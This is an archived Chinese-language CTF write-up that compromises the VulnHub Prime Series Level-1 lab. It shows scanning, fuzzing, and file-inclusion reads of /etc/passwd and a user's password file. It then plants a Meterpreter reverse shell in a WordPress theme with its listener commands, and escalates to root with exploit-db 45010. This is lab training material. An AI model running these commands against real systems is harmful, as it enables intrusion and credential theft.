---
title: Prime_Series_Level-1靶场 实战
author: kanade-chan
blog_name: KanaDE Notes
blog_url: https://kanade-chan.top/
source_url: https://kanade-chan.top/ctf/Prime_Series_Level-1%E9%9D%B6%E5%9C%BA%20%E5%AE%9E%E6%88%98.html
published_at: '2026-04-04'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- VulnHub
- 网络安全
summary: 1. 靶场介绍 Prime 是 VulnHub 靶场环境中的一个入门级利用靶场。Prime 系列共有六个靶场，本次实战演示的是 2019 年发布的第一个环境。 2. 信息收集 首先，使用 nmap 对目标网段 192.168.23.0
  进行探测，定位靶机并获取开放端口。 靶机存活扫描靶机存活扫描 扫描结果显示目标靶机开...
license: 版权归原作者所有
content_hash: sha256:8dadeb08f6c2f2a1bb8a46c93942e75c09bd79e9ccc4265f54b98984a6fca4b8
---

> **原文标题**：Prime_Series_Level-1靶场 实战
> **作者 / 博客**：kanade-chan（[KanaDE Notes](https://kanade-chan.top/)）
> **原文链接**：<https://kanade-chan.top/ctf/Prime_Series_Level-1%E9%9D%B6%E5%9C%BA%20%E5%AE%9E%E6%88%98.html>
> **发布日期**：2026-04-04 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[KanaDE](https://kanade-chan.top/)2026/4/4大约 2 分钟CTFWriteupPentest网络安全VulnHub

---

##

Prime 是 VulnHub 靶场环境中的一个入门级利用靶场。Prime 系列共有六个靶场，本次实战演示的是 2019 年发布的第一个环境。

---

##

首先，使用 `nmap` 对目标网段 `192.168.23.0` 进行探测，定位靶机并获取开放端口。

```bash
nmap -sV -p- 192.168.23.156
```

![靶机存活扫描](./images/01.webp)

靶机存活扫描

扫描结果显示目标靶机开放了 **22 (SSH)** 和 **80 (HTTP)** 端口。22 端口通常需要凭据，因此我们从 80 端口入手。

###

使用 `dirb` 扫描站点目录结构：

```bash
dirb http://192.168.23.156
```

![目录扫描](./images/02.webp)

目录扫描

扫描发现 `dev` 目录，且靶机运行着 **WordPress** 服务。

###

![dev目录浏览](./images/03.png)

 进入 `/dev` 目录看一眼，并没有什么东西。从根目录进一步探测，并使用 `-X` 参数指定搜索 `.txt` 和 `.php` 文件：

```bash
dirb http://192.168.23.156/ -X .txt,.php
```

![文件类型扫描](./images/04.webp)

文件类型扫描

![查看txt内容](./images/05.webp)

查看txt内容

扫描结果发现了三个文件：

- `dev` (目录)
- `secret.txt`
- `image.php`
- `location.txt`

查看 `secret.txt`，发现了一个提示（Hint）：需要寻找一个 `php` 文件，并通过参数传递来读取 `location.txt` 的内容。

![查看txt内容](./images/06.png)

查看txt内容

---

##

###

利用 `wfuzz` 查找可能存在的参数：

```bash
wfuzz -w /usr/share/wfuzz/wordlist/general/common.txt --hw 12 http://192.168.23.156/index.php?FUZZ
```

- **命令解释**：
  - `-w`: 指定单词列表。
  - `--hw 12`: 设置忽略响应头长度为 12 的返回，以筛选异常结果。
  - `FUZZ`: 占位符。

![wfuzz测试结果](./images/07.webp)

wfuzz测试结果

测试发现 `file` 参数有效。将 `location.txt` 传给该参数，提示我们使用 `secrettier360` 参数并访问 `image.php`。

![file参数传参](./images/08.webp)

file参数传参

###

利用 `image.php` 读取系统敏感文件：

```http
http://192.168.23.156/image.php?secrettier360=/etc/passwd
```

![secrettier360参数利用](./images/09.webp)

secrettier360参数利用

提示建议去 `/home/saket/` 目录下查找 `password.txt`：

```http
http://192.168.23.156/image.php?secrettier360=/home/saket/password.txt
```

![读取password.txt](./images/10.webp)

读取password.txt

获取到密码后，推测其为 WordPress 的管理员密码。根据 `/etc/passwd` 发现用户 `victor`，结合访问 `http://192.168.23.156/wordpress/wp-login`，成功登录后台。

![WordPress后台登录](./images/11.webp)

WordPress后台登录

---

##

###

在 WordPress 后台的 **Appearance -> Theme Editor** 中，修改 `secret.php` 文件，植入反弹 Shell 代码（使用 `msfvenom` 生成的 PHP Meterpreter 马）。

**监听准备 (Kali)：**

```bash
msfconsole
use exploit/multi/handler
set LHOST 172.19.15.230
set payload php/meterpreter/reverse_tcp
run
```

**触发反弹：**
 访问植入代码的页面：`http://192.168.23.156/wordpress/wp-content/themes/twentynineteen/secret.php`。

![成功获取反弹shell](./images/12.webp)

成功获取反弹shell

###

获取 Shell 后确认系统为 **Ubuntu 16.04**。使用 `searchsploit` 寻找提权漏洞：

```bash
searchsploit 16.04 ubuntu
# 找到 linux/local/45010.c
```

**编译并执行：**
 由于编译环境 GLIBC 版本差异，使用 `-static` 参数进行静态编译：

```bash
gcc /usr/share/exploitdb/exploits/linux/local/45010.c -o 45010 -static
```

在 MSF 会话中上传并执行：

```bash
upload ~/45010 /tmp/45010
shell
cd /tmp
chmod +x 45010
./45010
whoami
# 输出: root
```

**提权成功！**

最近更新: 2026/12/23 14:20

贡献者: sunsi,kanaDE

[上一页

MISC2 Writeup](/ctf/MISC2-Writeup.html)[下一页

PWN入门浅记](/ctf/PWN%E5%85%A5%E9%97%A8%E6%B5%85%E8%AE%B0.html)
